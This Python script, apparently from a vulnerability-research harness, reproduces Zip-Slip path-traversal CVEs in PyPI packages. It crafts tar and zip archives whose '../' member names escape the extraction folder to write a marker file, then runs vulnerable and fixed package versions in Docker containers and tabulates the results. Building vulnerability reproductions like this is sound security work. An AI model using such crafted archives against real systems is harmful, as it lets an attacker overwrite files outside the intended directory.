"""Best-effort GENERIC end-to-end driver for the Zip-Slip subtype of PyPI
path-traversal (archive extraction that writes outside the destination).

The generic file-read driver (pathtrav_generic_driver.py) cannot reach these: the
exploit is a crafted archive, not a path argument. This driver crafts a malicious
tar/zip whose member escapes via ``../`` to a fixed marker path OUTSIDE the
extraction destination, calls the patched extract function, and checks whether the
marker file was written. Escape on the vulnerable version + no escape on the fix ==
a differential PoV. No per-package witness; the archive + escape check are uniform.

Per case, inside python:3.11-slim: pip install pkg==version, then the inner probe
imports the patched module, finds candidate extract callables (module-level
functions / staticmethods from the patch hunks), and tries them against a crafted
archive in several argument shapes.

Outcome vocabulary: reproduced | no_escape | no_callable | import_error |
install_error | escapes_both | timeout.

Run from deltapov/:
    python -m deltapov.pypi_probe.pathtrav_zipslip_driver            # the 15 archive cases
    python -m deltapov.pypi_probe.pathtrav_zipslip_driver CVE-...    # subset
"""
import json
import re
import subprocess
import sys
from pathlib import Path

DATASET = Path(__file__).resolve().parents[2] / "dataset" / "pypi"
_OUT = Path(__file__).resolve().parents[2] / "results" / "pypi"

# The 15 archive/Zip-Slip cases identified from the generic-driver funnel by
# extract/unpack/tar/zip signals in the patch + candidate names. Frozen list so the
# run is reproducible; edit here (not mid-run) if the classifier is revised.
ARCHIVE_CASES = [
    "CVE-2017-0359", "CVE-2021-3281", "CVE-2022-23530", "CVE-2022-23531",
    "CVE-2025-8917", "CVE-2026-22871", "CVE-2026-23949", "CVE-2026-27641",
    "CVE-2026-27905", "CVE-2026-29780", "CVE-2026-29790", "CVE-2026-40258",
    "CVE-2026-40491", "CVE-2026-46383", "CVE-2026-50180",
]


def module_from_file(path: str):
    if not path.endswith(".py"):
        return None
    p = path[:-3]
    for pref in ("src/", "lib/"):
        if p.startswith(pref):
            p = p[len(pref):]
    if p.endswith("/__init__"):
        p = p[: -len("/__init__")]
    return p.replace("/", ".")


def analyze(entry: Path):
    diff = (entry / "patch.diff").read_text(encoding="utf-8", errors="replace")
    files = [l[6:].strip() for l in diff.splitlines() if l.startswith("+++ b/")]
    mods = [m for m in (module_from_file(f) for f in files) if m and "test" not in m.lower()]
    defs = re.findall(r"@@[^@]*@@\s*(?:async\s+)?(?:class\s+\w+.*?)?def\s+(\w+)", diff)
    defs += re.findall(r"^[+ ]\s*(?:async\s+)?def\s+(\w+)\s*\(",
                       "\n".join(l for l in diff.splitlines() if l[:1] in " +"), re.M)
    cands = [d for d in dict.fromkeys(defs) if not d.startswith("test")]
    return list(dict.fromkeys(mods)), cands[:10]


_PROBE = r'''
import importlib, inspect, sys, os, tempfile, tarfile, zipfile, io
MODULES = %(mods)r
CANDS = %(cands)r
MARK = "/tmp/DT_ZIPSLIP_PWNED"
ESC = "../" * 12 + "tmp/DT_ZIPSLIP_PWNED"   # escapes any dest under /tmp or deeper

def clean():
    try: os.remove(MARK)
    except Exception: pass

def make_tar(p):
    with tarfile.open(p, "w") as t:
        data = b"pwned"; info = tarfile.TarInfo(ESC); info.size = len(data)
        t.addfile(info, io.BytesIO(data))

def make_zip(p):
    with zipfile.ZipFile(p, "w") as z:
        z.writestr(ESC, "pwned")

def escaped():
    return os.path.exists(MARK)

def candidate_callables(mod):
    out = []
    for name in CANDS:
        obj = getattr(mod, name, None)
        if inspect.isfunction(obj): out.append((name, obj))
    for cn in dir(mod):
        try: c = getattr(mod, cn)
        except Exception: continue
        if inspect.isclass(c):
            for name in CANDS:
                m = c.__dict__.get(name)
                if isinstance(m, staticmethod): out.append((cn + "." + name, m.__func__))
    return out

def attempts(arc_path, dest, kind):
    # yield arg-tuples covering the common extract signatures
    yield (arc_path, dest)
    yield (dest, arc_path)
    yield (arc_path,)
    try:
        if kind == "tar":
            yield (tarfile.open(arc_path), dest)
            yield (tarfile.open(arc_path),)
        else:
            yield (zipfile.ZipFile(arc_path), dest)
            yield (zipfile.ZipFile(arc_path),)
    except Exception:
        pass

any_callable = False
for modname in MODULES:
    try: mod = importlib.import_module(modname)
    except Exception as e:
        print("PROBE_NOTE import_fail %%s: %%s" %% (modname, str(e)[:80])); continue
    for tname, fn in candidate_callables(mod):
        try: sig = inspect.signature(fn)
        except Exception: continue
        req = [p for p in sig.parameters.values()
               if p.kind in (p.POSITIONAL_ONLY, p.POSITIONAL_OR_KEYWORD) and p.default is inspect._empty]
        if len(req) > 3: continue
        any_callable = True
        for kind, maker in (("tar", make_tar), ("zip", make_zip)):
            dest = tempfile.mkdtemp(); arc = os.path.join(tempfile.mkdtemp(), "m." + kind)
            try: maker(arc)
            except Exception: continue
            for args in attempts(arc, dest, kind):
                clean()
                try: fn(*args)
                except Exception: pass
                if escaped():
                    print("POV_RESULT: SUCCESS via %%s (%%s)" %% (tname, kind)); clean(); sys.exit(0)
print("POV_RESULT: %%s" %% ("NO_ESCAPE" if any_callable else "NO_CALLABLE"))
'''


def run_version(pkg, version, mods, cands):
    probe = _PROBE % {"mods": mods, "cands": cands}
    cmd = ["docker", "run", "-i", "--rm", "python:3.11-slim", "sh", "-c",
           f"pip install --quiet {pkg}=={version} 2>/dev/null && python - "]
    try:
        r = subprocess.run(cmd, input=probe, capture_output=True, text=True, timeout=300)
    except subprocess.TimeoutExpired:
        return "timeout", ""
    out = r.stdout + r.stderr
    res = next((l.split("POV_RESULT:")[1].strip()
                for l in out.splitlines() if "POV_RESULT:" in l), None)
    if res is None:
        if "No matching distribution" in out or "Could not find" in out or "ERROR:" in out:
            return "install_error", out[-160:]
        return "import_error", out[-160:]
    if res.startswith("SUCCESS"):
        return "escape", res
    return ("no_callable", "") if res == "NO_CALLABLE" else ("no_escape", "")


def main() -> int:
    want = [a for a in sys.argv[1:] if not a.startswith("-")]
    cve2dir = {}
    for e in DATASET.iterdir():
        a = e / "advisory.json"
        if a.exists():
            cve2dir[json.loads(a.read_text(encoding="utf-8")).get("cve_id", "")] = e
    targets = want or ARCHIVE_CASES

    rows = []
    for cve in targets:
        e = cve2dir.get(cve)
        if not e:
            rows.append({"cve": cve, "outcome": "no_dataset_entry"}); continue
        adv = json.loads((e / "advisory.json").read_text(encoding="utf-8"))
        pkg, vv, fv = adv["package"], adv.get("version"), adv.get("fixed_version")
        mods, cands = analyze(e)
        row = {"cve": cve, "package": pkg, "vuln": vv, "fixed": fv,
               "modules": mods, "candidates": cands}
        if not (vv and fv) or not mods or not cands:
            row["outcome"] = "no_entry_or_version"; rows.append(row)
            print(f"{cve:16s} {pkg:16s} -> no_entry_or_version", flush=True); continue
        v_state, v_note = run_version(pkg, vv, mods, cands)
        row["vuln_state"] = v_state
        if v_state == "escape":
            f_state, _ = run_version(pkg, fv, mods, cands)
            row["fixed_state"] = f_state
            row["outcome"] = "reproduced" if f_state != "escape" else "escapes_both"
            row["via"] = v_note
        else:
            row["outcome"] = v_state
        rows.append(row)
        print(f"{cve:16s} {pkg:16s} vuln={v_state:13s} -> {row['outcome']}", flush=True)

    from collections import Counter
    funnel = Counter(r["outcome"] for r in rows)
    repro = funnel.get("reproduced", 0)
    n = len(rows)
    summary = {"n_attempted": n, "reproduced": repro, "funnel": dict(funnel), "rows": rows}
    _OUT.mkdir(parents=True, exist_ok=True)
    (_OUT / "pathtrav_zipslip.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")

    md = ["# PyPI path-traversal — Zip-Slip subtype, generic end-to-end driver\n",
          f"Attempted {n} archive-extraction cases. A crafted tar/zip whose member "
          "escapes via `../` to a fixed marker outside the destination; a write on the "
          "vulnerable version + none on the fix is a differential PoV.\n",
          f"**Reproduced end-to-end: {repro}/{n}.**\n", "## Funnel\n", "| outcome | n |", "|---|---|"]
    for k, v in funnel.most_common():
        md.append(f"| {k} | {v} |")
    md += ["", "## Reproduced\n", "| case | package | vuln->fixed | via |", "|---|---|---|---|"]
    for r in rows:
        if r["outcome"] == "reproduced":
            md.append(f"| {r['cve']} | {r['package']} | {r['vuln']}->{r['fixed']} | {r.get('via','')} |")
    md.append("\n`no_callable` = the vuln version's extract is a method needing an "
              "instance or the guarded wrapper only exists post-fix; `no_escape` = the "
              "function ran but did not write outside dest (already guarded, or needs a "
              "different archive shape); `import_error` = heavy deps missing on slim.\n")
    (_OUT / "pathtrav_zipslip.md").write_text("\n".join(md) + "\n", encoding="utf-8")
    print(f"\nReproduced {repro}/{n}. Funnel: {dict(funnel)}")
    print(f"[written] {_OUT/'pathtrav_zipslip.md'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
